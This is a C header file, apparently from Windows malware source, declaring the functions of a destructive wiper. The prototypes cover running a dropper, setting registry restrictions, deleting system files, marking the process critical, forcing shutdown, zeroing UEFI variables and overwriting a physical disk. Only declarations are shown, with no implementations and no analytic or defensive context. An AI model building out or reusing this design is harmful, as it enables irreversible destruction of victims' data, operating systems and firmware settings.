#pragma once
#include "optmizer.h"

#define EFI_GLOBAL_VARIABLEW L"{8BE4DF61-93CA-11D2-AA0D-00E098032B8C}"
#define EFI_GLOBAL_VARIABLEA "{8BE4DF61-93CA-11D2-AA0D-00E098032B8C}"

BOOL 
WINAPI 
ExecuteDropper(VOID);

VOID
WINAPI
SetRegRestriction(VOID);

VOID
WINAPI
DeleteSystemFiles(VOID);

VOID
WINAPI
SetCriticalProcess(VOID);

VOID
WINAPI
ForceShutdownSystem(VOID);

VOID
WINAPI
ZeroUEFIVariables(VOID);

BOOL
WINAPI
OverwriteDisk(
    _In_ LPCWSTR lpszPhysicalDisk
);